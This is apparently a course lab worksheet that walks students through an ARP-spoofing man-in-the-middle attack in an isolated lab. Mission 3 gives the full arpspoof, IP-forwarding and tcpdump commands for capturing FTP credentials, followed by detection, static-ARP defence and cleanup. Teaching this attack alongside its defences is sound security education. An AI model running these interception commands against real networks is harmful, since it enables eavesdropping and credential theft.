# Week 14 · Practice: six missions

> [!CAUTION]
> Use only your own isolated lab (`192.168.56.0/24`) or the sample files.

```mermaid
flowchart LR
  M1["1. Read the notebook<br/>5 min"]
  M2["2. See the lie first<br/>10 min"]
  M3["3. Sit in the middle<br/>15 min"]
  M4["4. Catch yourself<br/>10 min"]
  M5["5. Pin and retry<br/>10 min"]
  M6["6. Clean up<br/>5 min"]
  B["Boss: teach it"]
  M1 --> M2 --> M3 --> M4 --> M5 --> M6 --> B
  style M1 fill:#0f7a45,color:#fff,stroke:#0f7a45
  style M2 fill:#1363d2,color:#fff,stroke:#1363d2
  style M3 fill:#6a35c9,color:#fff,stroke:#6a35c9
  style M4 fill:#94552c,color:#fff,stroke:#94552c
  style M5 fill:#b82424,color:#fff,stroke:#b82424
  style M6 fill:#0b6f80,color:#fff,stroke:#0b6f80
  style B fill:#1b1a17,color:#ffcb2e,stroke:#ffcb2e
```

Try first. Then the hint. Then the commands.

## 🟩 Mission 1: Read the notebook (5 min)

**Goal:** Write down the real MAC of .20 as the victim sees it.

<details><summary>💡 Hint</summary>

Ping first so there is an entry.

</details>

<details><summary>⌨️ Commands</summary>

**Victim .30**

```bash
ping -c1 192.168.56.20
```

**Victim .30**

```bash
ip neigh show 192.168.56.20
```

</details>

- [ ] **Done when:** You have the real MAC on paper.

## 🟦 Mission 2: See the lie first (10 min)

**Goal:** Read a forged reply and the sample capture without sending anything.

<details><summary>💡 Hint</summary>

One script prints, one tool reads.

</details>

<details><summary>⌨️ Commands</summary>

**Week folder**

```bash
python3 demo/craft_arp.py
```

**Week folder**

```bash
tshark -r demo/samples/arp-spoof.pcap | head
```

</details>

- [ ] **Done when:** You can point to the claimed IP and the claiming MAC.

## 🟪 Mission 3: Sit in the middle (15 min)

**Goal:** Make the victim and .20 both believe you, then read an FTP login.

<details><summary>💡 Hint</summary>

Forwarding first. Two arpspoof terminals. Lie about .20, not about .1.

</details>

<details><summary>⌨️ Commands</summary>

**Kali**

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

**Kali, terminal 1**

```bash
sudo arpspoof -i eth1 -t 192.168.56.30 192.168.56.20
```

**Kali, terminal 2**

```bash
sudo arpspoof -i eth1 -t 192.168.56.20 192.168.56.30
```

**Kali, terminal 3**

```bash
sudo tcpdump -i eth1 -A 'tcp port 21'
```

**Victim .30**

```bash
ftp 192.168.56.20
```

</details>

- [ ] **Done when:** You saw USER and PASS on Kali.

## 🟫 Mission 4: Catch yourself (10 min)

**Goal:** Detect the spoof from a capture.

<details><summary>💡 Hint</summary>

Capture only ARP while the attack runs.

</details>

<details><summary>⌨️ Commands</summary>

**Kali**

```bash
sudo timeout 10 tcpdump -i eth1 -w arp.pcap arp
```

**Week folder**

```bash
python3 demo/arp_monitor.py arp.pcap
```

</details>

- [ ] **Done when:** The detector printed ALERT for the address you faked.

## 🟥 Mission 5: Pin and retry (10 min)

**Goal:** Make the victim immune for .20, then attack again.

<details><summary>💡 Hint</summary>

Use a permanent entry with the MAC from mission 1.

</details>

<details><summary>⌨️ Commands</summary>

**Victim .30**

```bash
sudo ip neigh replace 192.168.56.20 lladdr <real MAC> dev enp0s8 nud permanent
```

**Victim .30**

```bash
ip neigh show 192.168.56.20
```

</details>

- [ ] **Done when:** The entry stays PERMANENT and Kali sees no login.

## 🟨 Mission 6: Clean up (5 min)

**Goal:** Leave the lab as you found it.

<details><summary>💡 Hint</summary>

Stop the lies, turn forwarding off, remove the pin.

</details>

<details><summary>⌨️ Commands</summary>

**Kali**

```bash
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
```

**Victim .30**

```bash
sudo ip neigh flush all
```

**Victim .30**

```bash
sudo ip neigh del 192.168.56.20 dev enp0s8
```

</details>

- [ ] **Done when:** ip_forward is 0 and no permanent entry is left.

## 🏁 Boss level: teach it (20 min)

Draw the victim, the server and the attacker. Show the two lies. Then name one switch control for ARP and one for DHCP.

- [ ] Done

## My notes / blockers

-
